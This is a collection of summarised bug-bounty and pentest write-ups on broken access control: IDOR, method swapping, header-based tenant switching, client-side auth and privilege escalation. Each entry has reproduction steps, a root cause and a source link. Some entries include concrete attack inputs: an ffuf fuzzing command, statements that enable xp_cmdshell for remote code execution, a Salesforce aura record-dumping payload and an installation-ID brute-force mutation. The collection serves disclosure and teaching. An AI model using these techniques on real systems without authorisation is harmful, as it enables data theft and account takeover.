## Broken function-level authorization: dropping the username and the user-id turned a profile PATCH into a GET that returned every user's PII

**Target:** Confidential company API (Postman collection pentest)

**Severity/Bounty:** N/A (internal pentest)

1. Import the API collection into Postman and route all traffic through Burp (Postman proxy settings -> 127.0.0.1:8080) so every call is visible.
2. The collection has `PATCH /users/{user-id}` for profile updates with a body containing `username`.
3. In Repeater, strip the body parameter `username` and remove the `{user-id}` path segment, then change the method from `PATCH` to `GET`.
4. Forward: `GET /users` (or `/users/` with no id) returns the full user list with PII - the function-level check was applied only to the PATCH route, not to the GET variant of the same handler.
5. Confirm with a second, lower-privileged account and with no body at all.
6. Report BFLA: authorization must be enforced per handler/route, not per HTTP verb, and collection-level \"admin only\" must be re-checked server-side.
Root cause: Authorization is enforced on the PATCH route but not on the GET variant of the same resource, so removing the object id and switching the method returns the entire user table.

> Source: https://webresearcher007.medium.com/broken-function-level-authorization-leads-to-disclosing-pii-information-of-all-company-users-35aee60b287b

---

## Mobile app: flipping ref_type from 0 to 1 turned a normal API call into an admin call ($500)

**Target:** Mobile app (private program) - Android, tested through an emulator

**Severity/Bounty:** USD 500

1. Route the Android emulator through Burp: set the emulator's proxy to your host, install the Burp CA (user cert is enough if the app does not pin), and confirm HTTP history is populating.
2. Use the app normally and read every request - the interesting one carried `ref_type=0`.
3. Fuzz that single parameter: try the small integer range and note the different responses (`ref_type=1` returned a different result set).
4. `ref_type=1` gave the request administrator semantics - with it, the same endpoint allowed deleting sessions belonging to other users.
5. Confirm the impact server-side: delete one of your own sessions with the tampered value, then a second account's, and observe the effect.
6. Report the server-side privilege decision being taken from a client-supplied flag, and note the app had no certificate pinning (which is what made the test possible).
Root cause: The API derives the caller's privilege level from the client-supplied ref_type parameter instead of from the authenticated session, so setting it to 1 grants admin actions.

> Source: https://infosecwriteups.com/making-500-by-flipping-a-0-to-1-d2f5a36f3f84

---

## Broken access control on a mobile API: one unauthenticated endpoint exposed 50,000 users' private videos ($1,600)

**Target:** Private program - most-used social media app of 2022 (mobile)

**Severity/Bounty:** USD 1600

1. Install the mobile app on a test phone and MITM it (Burp/mitmproxy on the laptop, phone proxy pointed at it, CA installed) so every request is visible.
2. Use every feature - tap every button, open every screen - and collect the endpoints in the proxy history.
3. One endpoint used to fetch "my videos" turned out to be unauthenticated: replay it with no cookies/token at all.
4. The response is a full list of user ids plus direct links to their private videos - about 50,000 US users in this case, data in clear.
5. Confirm the data is not public content: pick an entry, check that the video link is not reachable from the normal UI, and that no auth is required on the API path.
6. Report to the vendor (this earned a private HackerOne invite) and stop reading further rows - capture a minimal redacted sample as evidence.
7. Report the missing authentication/authorization on the endpoint, not just the data exposure.
Root cause: The mobile API endpoint that lists a user's private videos performs no authentication or ownership check, so anyone who knows the URL receives every user's video list and direct links.

> Source: https://medium.com/@maxime21160/how-i-hack-the-most-popular-social-media-in-2022-f3e490a6adc2

---

## JS-discovered organization/update endpoint: a session_id plus one fuzzed field let a normal user do support-only edits

**Target:** Redacted SaaS (target.com) - multi-tenant project management

**Severity/Bounty:** Not stated (private program)

1. Read the JS: the app calls `https://target.com/endpoints/organization/<ACTION>`; one bundle defines `saveOrganization` as `PUT /endpoints/organization/update` with a JSON body - an action the UI says only admin/support can perform.
2. Send the request with no body - 500. Send `{"hello":"goodbye"}` - the error becomes `"This user does not have admin access!"`, so the endpoint parses the body and then checks a role.
3. The auth token is carried under different parameter names per endpoint (`code`, `token`, `session_id`, `access`, `org_id`, `user`, ...). Use Param Miner over the proxy history to collect every name the target uses.
4. Send your own token as `{"session_id":"<your token>"}` - the answer is now `"No data to update"`, i.e. the session was accepted and the role check passed (the handler authenticates the token *inside the body*).
5. Fuzz the remaining body keys with a parameter-name wordlist (SecLists `burp-parameter-names.txt`), keeping `session_id` fixed and setting `"<fuzz>":"changevalueeeee"`; watch for a different status code/length.
6. The winning key is the organization's name/email field - the request now changes values that the UI reserves for admin/support.
7. Confirm the change in the UI, restore it, and report the missing function-level authorization: the endpoint must check the role for the *action*, not just validate a token found in the body.
Root cause: The organization-update endpoint accepts the caller's token as a body parameter and checks only that the token is valid, not that the caller holds the admin/support role required for the action, so any user can change protected organization fields.

> Source: https://medium.com/@bag0zathev2/how-i-used-js-files-inspection-and-fuzzing-to-do-admins-supports-stuff-dd4f700605a

---

## Invite-code enumeration leaked 2 million crypto-trading users' KYC data (Critical)

**Target:** Crypto trading platform (redacted) - /common/v2/user/getInviteUser

**Severity/Bounty:** Critical (bounty not disclosed)

1. Walk every feature; normal objects are protected by session tokens, CSRF and filters.
2. Focus on the invite feature: create an account, copy your invite code, open the signup page with it in another browser and capture the request.
3. In Burp history, `https://api.web3target.com/common/v2/user/getInviteUser?inviteCode=333333` returns the inviting user's record.
4. Swap `inviteCode` for another value (one indexed by Wayback, for example) and the response returns that user's data: fund volumes, private addresses, keys, usernames, email, phone, user/serial/request IDs, avatar and country code.
5. Nothing ties the invite code to a session - any code can be queried by anyone.
6. Prove scale with a small bounded sample plus a Wayback/Google check for indexed invite codes: 2M+ codes exist, i.e. the entire user base.
7. Report as unauthenticated access to all users' data; accepted as Critical.
Root cause: The invite-lookup API authorizes nothing beyond possession of the invite code, and those codes are publicly indexed and enumerable, exposing every user's account data.

> Source: https://medium.com/@safe.edges/if-you-think-invite-code-or-referral-code-is-useless-then-you-should-read-this-another-critical-e7bd4de973f

---

## Privilege revocation not enforced: a downgraded employee kept admin rights in an open tab ($1,500)

**Target:** Private Bugcrowd program - business/employee management platform

**Severity/Bounty:** USD 1500

1. Create two accounts (owner + employee) and drive them from two separate browsers.
2. As the owner, create a business and invite the second account as a normal employee.
3. In the employee's browser, confirm business settings are read-only at that access level.
4. As the owner, promote the employee to System administrator; refresh the employee tab - extra admin functions appear and business details become editable (invites are still blocked).
5. As the owner, set the employee back to the original employee level; the UI reflects the downgrade.
6. In the employee's tab do NOT refresh: edit and save the business name. The change is applied.
7. Verify from the owner's account that the name changed, proving the write went through. Report the missing server-side authorization re-check on state-changing requests.
Root cause: Authorization for business-settings writes is evaluated when the page is rendered rather than re-checked per request, so a session holding a stale elevated UI keeps write access after the role is downgraded.

> Source: https://medium.com/@thelinuxboy/30-minute-heist-how-i-bagged-a-1500-bounty-in-just-few-minutes-48753eb2028e

---

## Base64 teammate path: swapping the encoded email demoted the organisation owner (EUR 300)

**Target:** Private program - multi-role store platform (owner / managed owner / store owner / integrator)

**Severity/Bounty:** EUR 300

1. Create an owner account, invite a user as Store owner, then log in as that store owner and change the invited user's permission to Integrator while capturing the request.
2. The request is `POST /api/v1.0/fd25374/teammates/<base64(email|team-id)>` - the target is a base64-encoded path segment.
3. Decode it: `email|team-id`.
4. Encode the OWNER's email with the same team id and swap it into the path.
5. Send it - `200 OK`, and the owner is demoted in the UI.
6. Report: the teammate-management API checks the caller's role but never checks that the target account is lower-privileged than the caller, and identifies the target by a client-supplied base64 string.
Root cause: The teammate-management endpoint authorizes only on the caller's role and takes the target user from a base64-encoded client-supplied path, so a store owner can demote the organisation owner.

> Source: https://medium.com/@kashyapherry147/privilege-escalation-worth-of-300-b9a6eac3b0fa

---

## Facebook Creator Studio link survived an account sale: password reset and MFA could not revoke the old owner's access

**Target:** Facebook/Instagram Creator Studio (Meta)

**Severity/Bounty:** Not stated (paid)

1. Several Instagram pages had been linked to Creator Studio over time; one page was later sold to a friend, who changed its email, reset the password and enabled MFA.
2. Months later, open Creator Studio as the previous owner: the sold page is still listed and fully controllable.
3. Prove the link is independent of credentials: change the password on one of your own pages - Creator Studio access survives the change.
4. Try to revoke it from the Instagram app: revocation asks for the Facebook password of the account that performed the link (the attacker's), so the victim cannot remove it.
5. Confirm Instagram does not flag the page as linked to any external tool - the victim has no signal that a third party still holds access.
6. Report the authorization model: the third-party link is a separate credential that survives password reset, email change and MFA, and only the linking party can revoke it.
7. Fixed within 11 hours of the report.
Root cause: Creator Studio authorizes on a stored third-party link instead of the account's current credentials, and revocation requires the linking party's password, so a previous owner (or an attacker who linked the account) keeps control the victim cannot remove.

> Source: https://medium.com/@abdulparkar9554/facebook-creator-studio-misconfiguration-348b0ee38c31

---

## Project ID reflected in a hyperlink let an invited collaborator open the owner's settings URL

**Target:** thejulfikar.sh (HackerOne)

**Severity/Bounty:** Not stated

1. Create a project as owner and invite a second account as collaborator; the collaborator does not see "Settings & Collaborators".
2. As the collaborator, open the dashboard's "Base Settings" and hover the project-name hyperlink - the project ID is reflected in the URL.
3. Create a second project with the victim context and hover again to learn exactly where the ID appears in links.
4. Build the settings URL directly: `https://thejulfikar.sh/projects/<victim-project-id>/settings`.
5. The page loads with the owner's full privilege - settings and collaborator management for a project you were never invited to.
6. Report the missing object-level authorization on the settings route (the ID is discoverable and the server never checks membership).
Root cause: The project settings route authorizes on being logged in only and takes the project from the URL, so any authenticated user who learns a project ID can open and modify another project's settings.

> Source: https://thejulfikar.medium.com/privilege-escalation-through-id-reflection-9c0b4c7dd915

---

## Lower-privilege admin deletes the Super Admin by swapping userID in the DELETE request

**Target:** Private program (redacted.com) - workspace/team feature

**Severity/Bounty:** P3 per vendor (reporter argued higher)

1. Map the team feature: roles are Super Admin (workspace creator, cannot be removed by others), Admin (can invite and delete users), Read-Write and Read-Only.
2. Create Account A as Super Admin and invite Account B as Admin; as B, confirm the UI blocks removing A.
3. As B, invite Account C as Read-Write, then delete C and intercept: `DELETE /workspace/{workspaceID}/users/{userID}`.
4. The userID is alphanumeric and not guessable, so find an endpoint that lists members: `GET /workspaces/{workspaceID}/settings` returns every member - including the Super Admin's userID - and any member can call it.
5. Replay the DELETE with C's userID replaced by A's Super Admin userID: `DELETE /workspace/{workspaceID}/users/{superAdminID}` - 200.
6. Refresh as A: the Super Admin account is deleted and logged out. The workspace now belongs to the attacker's Admin account.
7. Report the missing role check (the handler verifies "caller is an admin" but never compares the target's role) plus the member-list endpoint that discloses the otherwise unguessable ID. The vendor rated it P3 over the reporter's objection but paid the bounty.
Root cause: The delete-member handler authorizes only on the caller's admin role and the client-supplied userID, never on the target's role relative to the caller, so any Admin can delete the Super Admin and take over the workspace.

> Source: https://v3d.medium.com/privilege-escalation-via-broken-authentication-a-story-of-220588d53d93

---

## The auth header was AES-encrypted client-side with a key in the JS bundle, so any owner address could be forged

**Target:** NFT marketplace crosea.io

**Severity/Bounty:** Critical (bounty not stated)

1. Connect a wallet to the NFT marketplace and sign the login message; inspect the requests that follow - no JWT, no session cookie, no auth value in localStorage.
2. Open the source bundle and search for `AES.encrypt`: the `auth` header is generated client-side from a hardcoded key, and its plaintext contains the wallet/owner address plus the request fields.
3. Lift the encryption function out of the bundle (or re-implement it with the same key, mode and IV) and encrypt your own header to learn the exact plaintext structure.
4. Change the plaintext `owner_address`/`address` to a second controlled wallet, encrypt it, and send an authenticated edit request (the `/collection/edit` endpoint took `address` and `owner address`) - the response succeeds.
5. Re-point the values at a victim collection to demonstrate editing another user's data, then restore anything you changed.
6. Report that authorization is derived from a client-generated, reversibly encrypted header whose key ships in public JS: any client-side auth value must be treated as attacker-controlled. (Reported 13 Mar 2023, fixed 20 Mar 2023.)
Root cause: The API trusted an `auth` header built client-side by AES-encrypting the owner address with a key embedded in the public JS bundle, so anyone could mint an authorization header for any address.

> Source: https://aminudin.medium.com/change-any-user-data-on-nft-marketplace-crosea-io-cd3b28446ae8

---

## Tenant isolation was enforced by a custom `X-Organization-Unit` header, and an old API version still exposed the same data

**Target:** API-heavy SaaS platform (bug bounty)

**Severity/Bounty:** High (cross-tenant IDOR plus API version downgrade)

1. Read the API calls of your own organisation: `GET /auth/api/v2/users` carries `Authorization: Bearer <JWT>`, `X-Csrf-Token`, and a custom `X-Organization-Unit: <ORGANIZATION_ID>` header that names the tenant.
2. Change only `X-Organization-Unit` to another organisation's id: the response now lists that organisation's users. The server scopes the query by the header instead of by the session.
3. The interesting part is the header is a routing concern, so a validation layer would be the natural place to enforce it - and it is missing there.
4. Then walk the API version down: the same call answered on `/auth/api/v1/users`, where the older code path performs weaker (or no) tenant checks. The downgrade was accepted and returned data as well.
5. Report the header-scoped IDOR and the surviving legacy version together, and check whether the same header is honoured on every endpoint (write endpoints included) and by the mobile/app clients.
Root cause: The server took the tenant scope from a client-supplied header and from the API version in the path instead of from the authenticated session, so cross-tenant access was a one-line change.

> Source: https://laz0rde.medium.com/api-endpoints-manipulation-for-fun-profit-73ee9622b297

---

## Signing up on the client's Axure Cloud account dropped the tester straight into the customer's workspace

**Target:** Axure Cloud tenant of a company (private bug bounty)

**Severity/Bounty:** Critical (create/edit/delete of the customer's design projects)

1. Recon with the automation tools: subdomain enumeration plus a screenshot of every host surfaces `app.axure.cloud`, a UX-prototyping platform the company uses.
2. Register a fresh account there with throwaway details.
3. After signup the platform redirects into the company's own Axure Cloud workspace - not an empty personal workspace, but the tenant that holds the client's projects.
4. In that workspace the account can create, edit and delete the employees' design projects: an unauthenticated-by-the-customer registration yields write and delete access to their IP.
5. Prove the impact by listing the projects and editing a copy of one (do not delete their work), then report.
6. Root cause to point at: the workspace assignment on signup (tenant id in the request or in the redirect) is client-controlled or defaults to the first/only tenant.
Root cause: Workspace assignment during self-registration was not tied to the tenant the account was created for, so any new signup landed inside the existing customer's workspace with full project rights.

> Source: https://medium.com/@atomiczsec/one-bug-at-a-time-admin-panel-access-im-now-an-employee-7f4c03537950

---

## An `X-Original-URL` header plus a client-side-only email check chained into cross-organisation account takeover

**Target:** Job/recruitment platform (bug bounty)

**Severity/Bounty:** High (account takeover across organisations, up to CEO level)

1. Log in and note the alphanumeric user id in the URLs; the `/employer` endpoint with an unauthorized id answers 404, and the POST variant answers 403 - so the request is valid, the permission is not.
2. Run Param Miner over the request: it reveals a hidden `X-Original-URL` header and a hidden `employerId` body parameter.
3. Send `X-Original-URL: /employer/search` with `{"employerId":"<other org id>"}` and the response lists the users of that organisation - candidates, recruiters and their metadata.
4. Now take over any of them: the "Edit User Details" request is only validated on the client for the email field, so replace the user id in the request body with the victim's id and put your own email in the email field.
5. The server accepts it - the account's email is now yours, so the password-reset flow delivers the reset link to you and you own the account (recruiter, admin, CEO - the role is irrelevant).
6. Report the chain: header-based routing override, cross-tenant listing and client-side-only validation of a sensitive field.
Root cause: The server trusted a client-supplied `X-Original-URL` override and an `employerId` parameter for tenant scope, and validated the email change only in the browser, so accounts could be taken over across organisations.

> Source: https://medium.com/@gb452011/multiple-organization-full-account-take-over-via-privilege-escalation-9d164ba10444

---

## User enumeration led to a full user dump, then a JS-revealed admin route that skipped every access check

**Target:** Web application (bug bounty)

**Severity/Bounty:** Critical (admin account access)

1. The login form enumerates accounts: submitting an e-mail answers differently for an existing and a non-existing user.
2. Change the same POST to a GET and the response changes again - try `GET /api/users` and it returns 64 user records in one call.
3. Read the application's `main.js` and collect the routes it references; among them is an admin route (e.g. `admin/country-dashboard`) that no route guard protects.
4. Request that route with your own session: the server returns the admin area - the access control existed only in the frontend routing.
5. Inside, the admin's encrypted password hash is exposed, and you can create new accounts from the admin panel.
6. Report the chain in this order (enumeration -> unauthenticated user dump -> unprotected admin route) because each step is what makes the next one reachable.
Root cause: Administrative routes were guarded only in the client-side router while the API served them to any session, and an unauthenticated endpoint exposed the full user list.

> Source: https://medium.com/@facu.tha/full-account-takeover-bug-bounty-7ac02e5b910a

---

## A leftover `runas` modal in the university portal logged the tester in as any staff member

**Target:** University results portal (bug bounty, confidential)

**Severity/Bounty:** Critical (result dumping as staff/admin)

1. During the results season, browse the university portal; under load the page source is served without minification and a modal appears - `runas` - with an input field.
2. Type a single letter into that field and a dropdown lists accounts: `admin`, `adminast1`, `acadmeicadmin`, and more.
3. Pick `asstadmin` and press the login button inside the modal - the session is created as that user, with no password and no OTP.
4. The account has no result data yet, but the role list gives the map: type `exam` and the dropdown offers the exam-cell accounts - continue stepping up through the privilege names until the account that owns the marks.
5. With the right role the portal exposes the students' results (marks, exam centre, valuation centre), which is the impact.
6. Report it as a broken access control backdoor: an authentication bypass left in the deployment, with a role list that enumerates every privileged account.
Root cause: The portal shipped an unauthenticated run-as modal that created a session for any account the user named, and the dropdown disclosed the privileged account names.

> Source: https://infosecwriteups.com/how-i-was-able-to-find-bac-on-the-university-website-leading-to-result-dumping-36e1f35fbecd

---

## A GET request carrying a JSON body slipped past the 403 on the report download

**Target:** SaaS reporting platform (bug bounty)

**Severity/Bounty:** High (cross-tenant data access)

1. The report flow is two steps: a POST builds the report and returns a report id, a GET with that id downloads the server-generated PDF. Anything outside your role or client space answers 403, and the usual 403-bypass batteries do nothing.
2. Build the GET by hand from the POST - same path, same headers - and leave the JSON body and its `Content-Length` in place (`GET /api/v1/reportservice/details/{clientname}/456` with `Content-Type: application/json` and the body `{"clientname":"aaa","startDate":"...","endDate":"..."}`).
3. The server processes the body parameters even on a GET request, so the client name from the body wins over the one in the path and the 403 never triggers: the report of another client is returned.
4. That is the "fat GET" pattern - a GET that carries a body, which many frameworks and proxies happily process even though the specification does not require it.
5. Report it as an authorization bypass: the server must not derive the tenant from a request body on a GET (and GET requests with bodies should be rejected or ignored).
Root cause: The authorization check ran against the path while the tenant was taken from the request body, so a GET carrying a JSON body bypassed the 403 and returned another client's report.

> Source: https://medium.com/techiepedia/fat-get-authorization-bypass-521a1ca37b6e

---

## Rails multi-tenancy by subdomain: the session cookie was not scoped to the tenant, so the Host header chose whose data you saw

**Target:** School management platform (Ruby on Rails, one subdomain per school)

**Severity/Bounty:** High (cross-tenant data access)

1. The platform gave every school its own subdomain (`schoolbob.example.com`, `schooljohn.example.com`) and the login was correctly tenant-scoped: Bob's credentials on John's page fail.
2. Log in as Bob on his own subdomain, then take any authenticated request - `GET /dashboard/Users/` with the `_Session` cookie - and change the `Host` header to the other school's subdomain.
3. The session cookie is not bound to the tenant it was issued for, so the request is processed in the context of the Host header: Bob's session now returns John's users.
4. That is the same trick as password-reset poisoning, applied to routing: the tenant is chosen by a client-controlled header, and the session is not scoped to it.
5. Report with the two requests side by side. The fix is to bind the session to the tenant server-side (store the tenant id in the session and compare it with the host) - never trust the Host header alone for tenant selection.
Root cause: The tenant was selected from the client-controlled Host header while the session was only scoped to the user, not to the tenant, so a session could be replayed against another tenant's subdomain.

> Source: https://medium.com/@Mr3Moe/missing-session-scopes-lead-to-authentication-bypass-2e1cdaebda7b

---

## A forgotten order endpoint handed out session cookies, and every order of the retailer became readable

**Target:** Large retail programme (private, $15,000 bounty)

**Severity/Bounty:** Critical (mass order data breach)

1. Hunt for old endpoints with dorks instead of the usual subdomain sweep - the programme's own order subdomain turned up `https://orders.target.tld/webapp/wcs/stores/servlet/OrderView?orderId=002233893`, which answered 403.
2. Take the same path to the Wayback Machine: the archived version exposes a sibling endpoint, `.../servlet/MailOid?orderId=003163553&mailId=a1c156c4-...`, which answers 200.
3. The response body is blank, but the headers are the finding: the server sets `WC_PERSISTENT`, `WC_AUTHENTICATION_` and `WC_USERACTIVITY_` cookies - a WebSphere/commerce session - for a request that carried no authentication at all.
4. Replay those cookies against `OrderView?orderId=003163553`: the order loads, with the customer's details.
5. The `mailId` looked like the intended secret, but it is not: the same trick works with the other order id found earlier through dorking, so the session cookie is the actual bypass.
6. Enumerate a bounded set of order ids from the archive and report the count of readable orders as the impact.
7. Root cause: an unauthenticated endpoint that mints sessions, and an order view that trusts the session's existence instead of the order's owner. The order view must check ownership, and the endpoint must be removed.
Root cause: An archived endpoint without authentication created a session for the commerce application, and the order view accepted that session for orders belonging to other customers.

> Source: https://bxmbn.medium.com/how-i-prevented-a-mass-data-breach-15-000-bounty-bxmbn-1096e6400e3d

---

## Salesforce Lightning: guest users could read Case, User, Contact and Attachment objects through the aura controller

**Target:** Salesforce Lightning application (bug bounty)

**Severity/Bounty:** Critical (unauthenticated access to CRM objects)

1. Identify the platform: the application runs on Salesforce Lightning, so the interesting endpoint is `POST https://target.tld/s/sfsites/aura`.
2. Open `https://target.tld/s/` in the browser and capture one aura POST request from Burp - the request body is the `message` parameter plus `aura.context`, `aura.pageURI` and `aura.token`.
3. The root cause is object permissions: the instance grants Guest users (that is, unauthenticated visitors) read access to Case, Account, User, Contact, Document, ContentDocument, CaseComment, Note, Employee, Attachment, Lead, EmailMessage and more.
4. Rewrite the `message` parameter to call the standard list controller and ask for the objects directly: `{"actions":[{"id":"123;a","descriptor":"serviceComponent://ui.force.components.controllers.lists.selectableListDataProvider.SelectableListDataProviderController/ACTION$getItems","callingDescriptor":"UNKNOWN","params":{"entityNameOrId":"User","layoutType":"FULL","pageSize":100,"currentPage":0,"useTimeout":false,"getCount":false,"enableRowActions":false}}]}` and leave the other parameters untouched.
5. The response contains the records - names, e-mails, case data - with no session at all. Page through them to quantify the exposure, then stop.
6. Report the object permissions (the fix is on the Salesforce side: remove the Guest users' access) and mention the aura controller as the method used.
Root cause: The Salesforce instance exposed sensitive objects to the unauthenticated Guest profile, and the standard aura list controller returned those records without any session.

> Source: https://samshadow.medium.com/unveiling-vulnerabilities-loose-permissions-in-salesforce-lightning-pose-data-security-threats-41eaba372937

---

## A UAT subdomain left an HR admin panel open behind a single click on 'Sign in with Okta'

**Target:** Bounty programme (company HR platform), $3,000

**Severity/Bounty:** $3,000

1. The subdomain `uat.bounty.com` appeared in the enumeration but returned nothing; `gau` showed that it had been live earlier, so it was worth another look.
2. The naming pattern came from another engagement: a client used `payuat.client.com`, so the UAT hosts here probably follow the same convention. Brute-force the label with Burp Intruder (`$1$uat.bounty.com`) instead of the whole name.
3. Seven hits; most were 404 or 403, but `selfserviceuat.bounty.com` rendered a login page with two SSO buttons - "Sign in With Okta" and "Sign in With Office 365".
4. Clicking the Okta button - without any account of your own - dropped the tester straight into the HR administration panel: the UAT environment's SSO trust was misconfigured.
5. Record it with a screen recording, report it, and after a month of silence ask politely about the status; the company paid $3,000 for the same report.
6. The transferable part is the enumeration: a UAT subdomain is a great candidate, its name often follows the pattern you have seen elsewhere, and SSO buttons on a test environment deserve exactly one click.
Root cause: A test-environment subdomain exposed an HR admin panel because its single sign-on button completed the flow without an account, and the panel was reachable unauthenticated.

> Source: https://medium.com/@ratnadip1998/my-unbelievable-hack-into-hr-admin-a-bug-bounty-tale-853338770d8c

---

## The app-installation request carried the store hash and the scopes, so the app was installed in someone else's store

**Target:** Store-management platform on Bugcrowd (public programme)

**Severity/Bounty:** Critical (full takeover of any store in the organisation)

1. The platform integrates third-party applications, and installing one requires granting permissions. The installation request carries the scope list and a `context` object that names the store the app is being installed into.
2. Everything in that request is client-controlled, so install the app in your own store as normal, then edit the request: replace the store hash in the context with the victim's store hash (`https://cdn11.target.tld/s-yekne1dmpo`).
3. The victim store hash is easy to obtain - open the victim's store as a normal user and read it out of the page source.
4. The app installs itself into the victim's store. The next question is what it can do there, and the answer comes from the scope list: capture the request that creates a "Store Level API Key" to see the full set of scope values the platform supports.
5. Put the full scope list (all roles) into the installation request and repeat it - the app now holds every permission in the victim's store.
6. Replaying the app's own requests from the victim's store returned a "Platform-data" endpoint carrying an access token - a complete takeover of that store.
7. Report the chain: the store context and the scope list must be derived from the session and the server-side grant, never from the request.
Root cause: The application-installation request let the client choose both the target store and the granted scopes, so an attacker could install a full-permission app into another tenant's store and take it over.

> Source: https://medium.com/@ismailsaid1603/bac-leads-to-full-takeover-of-any-organisation-0fc21cf4cb5e

---

## Kafka ACL bypass - write-only user can read, delete and create consumer groups

**Target:** managed-services platform (Bugcrowd)

**Severity/Bounty:** P3 - Broken Authentication and Session Management > Privilege Escalation (bounty paid)

1. The platform sells managed Kafka/Redis/Cassandra clusters; connect to the Kafka cluster with SASL SCRAM-SHA-256 credentials via kafka-python (KafkaProducer/KafkaConsumer with sasl_plain_username/password, security_protocol SASL_SSL).
2. Create a testUser and grant it ONLY the topic-write ACL.
3. Using testUser's credentials, run a KafkaConsumer against the topic: reads succeed - and topic deletion and consumer-group creation also succeed despite the write-only ACL.
4. Cross-tenant message access is possible; report with the producer/consumer PoC code.

Root cause: Kafka ACL enforcement is not applied on the client path - read/delete/group operations are not checked against the user's granted ACLs.

> Source: https://medium.com/@kajol_singh/my-journey-into-bug-bounty-revealing-my-first-successful-discovery-81b5d2efcbde

---

## Subdomain fuzzing to admintest clone, 302 auth bypass, SQLQuery.aspx, xp_cmdshell RCE ($35k)

**Target:** admin.Target.com / admintest.Target.com (private Bugcrowd program)

**Severity/Bounty:** $35,000 total

1. Re-test an old target with subdomain fuzzing: ffuf -w subdomain_megalist.txt -u https://adminFUZZ.Target.com -c -t 350 -mc all -fs 0 - found admintest.Target.com (same backend as admin.Target.com).
2. admintest.Target.com redirects to /admin/login.aspx; JS references /admin/main.aspx which also redirects - but the 302 response's Content-Length is far too large for a redirect: the full admin page is served with it.
3. In Burp Match & Replace: change 302 Moved Temporarily to 200 OK, remove Location: /admin/Login.aspx?logout=y and remove the HTML redirect code - main.aspx becomes fully functional (server-side data, not a front-end-only bypass).
4. The same trick on adduser.aspx allows creating an admin account; another endpoint leaks admin usernames and passwords with no auth.
5. Log in with the new admin and open SQLQuery.aspx: SELECT * FROM users dumps all users including passwords and emails.
6. The database is MSSQL: SP_CONFIGURE "show advanced options",1; RECONFIGURE; SP_CONFIGURE "xp_cmdshell",1; RECONFIGURE; then xp_cmdshell 'whoami' - RCE.

Root cause: A legacy/test subdomain sharing the production backend, authentication enforced via client-honored 302 redirects instead of server-side authorization, and an exposed SQL console endpoint.

> Source: https://medium.com/@HX007/subdomain-fuzzing-worth-35k-bounty-daebcb56d9bc

---

## GitHub App integration hijack - sequential installation_id lets an attacker connect a victim's repo install to their own account

**Target:** third-party app integrating with GitHub (GitHub-side report)

**Severity/Bounty:** reported; GitHub closed as intentional design (app-side flaw)

1. Start a GitHub App integration from a third-party app: github.com/apps/<app_name>/installations/new, pick repositories, install - the app's callback receives https://[app_domain]/[...api_url...]/github/setup?installation_id=[installation_id]&setup_action=install
2. installation_id is a globally SEQUENTIAL integer shared across all GitHub installations (verified by integrating different apps and accounts - each install increments it).
3. The app's setup endpoint connects the installation to whichever account calls the connect mutation (GraphQL: mutation { integrationGithubConnect(installationId: "%s") { integration { id } lastSyncId }} with the caller's session) - there is no binding between the GitHub-side user and the connecting account.
4. Attack: predict the next installation_id range (e.g. 48547403-48547413), run the threaded brute-force runner against the connect mutation with the attacker's session cookies, then trigger/await a victim integration - when their installation_id is hit, the attacker's account is connected to the victim's repositories.
5. Result: unauthorized access to arbitrary private repositories (repo takeover via the integration).

Root cause: The integration callback trusts a globally-guessable sequential installation_id and binds it to the session that presents it, with no state/nonce tying the installation to the GitHub user who created it.

> Source: https://medium.com/@reuveinas/how-i-hacked-your-private-repository-in-github-and-got-jackshit-cb7c342570b2

---

## Method swapping - GET returns 403 but DELETE on the same route executes the destructive action

**Target:** website.com (user management routes)

**Severity/Bounty:** -> (critical; arbitrary account deletion)

1. Probe a protected resource route with its normal method: GET /users/1 -> HTTP 403 Forbidden.
2. Swap the HTTP method on the SAME route: DELETE /users/1 -> HTTP 200 OK - the server executes the delete.
3. Any user's account can be deleted simply by changing the request method on the resource URL.
4. Enumerate method x route combinations systematically (GET/POST/PUT/DELETE/PATCH on each discovered endpoint) - authorization is frequently wired to only one method.
5. Simple overlooked flaw class: before hunting complex bugs, method-swap every 403-bearing route.

Root cause: The route's authorization middleware only guards the originally intended HTTP method, so destructive verbs on the same path bypass the check entirely.

> Source: https://infosecwriteups.com/beware-of-method-swapping-unveiling-a-potential-security-vulnerability-cc66c867e3b2

---

## Forced browsing past the email-code gate - 16 attempts and Alt+Left into the profile ($300)

**Target:** public bug bounty program (undisclosed)

**Severity/Bounty:** $300

1. Context: an HTML injection in the profile was triaged P5 because reaching the profile requires an email-verification code.
2. To upgrade impact, attack the gate itself: navigate directly to https://example.com/account/profile (and the /sign-up/profile endpoint) instead of completing the code step.
3. Repeat the direct navigation (the author needed ~16 attempts) and use the browser back navigation (Alt + Left Arrow) between attempts.
4. The profile page eventually loads WITHOUT the code - the verification step is client-side sequencing, not a server-side gate.
5. With unauthenticated access to the profile, the P5 HTML injection upgrades to P4; the bypass itself paid $300.
6. Technique: when a multi-step signup/verification flow gates a page, hammer the FINAL page URL directly with forced browsing and back-navigation - wizard-style flows often leave the last step unprotected.

Root cause: The profile page performs no server-side check that the email verification code step was completed; the gate exists only in the client-side navigation flow.

> Source: https://medium.com/@jav333d/16-times-forced-browsing-leads-to-authentication-bypass-300-bounty-efc8bd52d310

---

## Response manipulation on the role picker - tamper the role list in the response, pick a higher role

**Target:** Crowd.Example.com (undisclosed SaaS)

**Severity/Bounty:** -> (privilege escalation)

1. Create two accounts with different privileges; the low-privileged user has only the 'schema creator' role.
2. Open the 'Change role' functionality under schema creator and capture BOTH request and response in Burp.
3. Intercept the RESPONSE: it carries the list of selectable roles - manipulate the 'role' parameter values from the lower roles to higher ones (e.g. Incentive_Reviewer) and forward it.
4. The browser now reflects the injected higher role in the picker; select it.
5. Access scheme payment details with the elevated role - the backend accepts the privileged action without re-validating the user's entitlement to that role.
6. Technique: role pickers/permission lists delivered in API responses are client-trusted state - tamper the RESPONSE (not the request) to expand the option set, then let the app submit the forged choice through its own flow.

Root cause: The server sends the selectable roles in the response and trusts the subsequent role-assignment submission without server-side verification that the chosen role is within the user's entitlement.

> Source: https://medium.com/@mrmaulik191/gaining-control-how-response-manipulation-leads-to-higher-privileges-394bdf5f552b

---

## The invisible DELETE - hidden REST verb on the profile endpoint resets the premium trial

**Target:** dashboard.target.io (undisclosed)

**Severity/Bounty:** low (EUR 50)

1. Open the edit-profile feature and capture the GET request: https://dashboard.target.io/users/ - forward it to Burp Repeater.
2. Change the HTTP method to DELETE and send - the account is deleted, although NO delete function is visible anywhere in the application's UI.
3. Re-create an account with the SAME email address - registration succeeds and a fresh free trial of the premium services begins.
4. Impact: unlimited premium-trial cycling by delete + re-register (temporary premium access); the attacker must reconfigure services each cycle - the acknowledged catch that kept severity low.
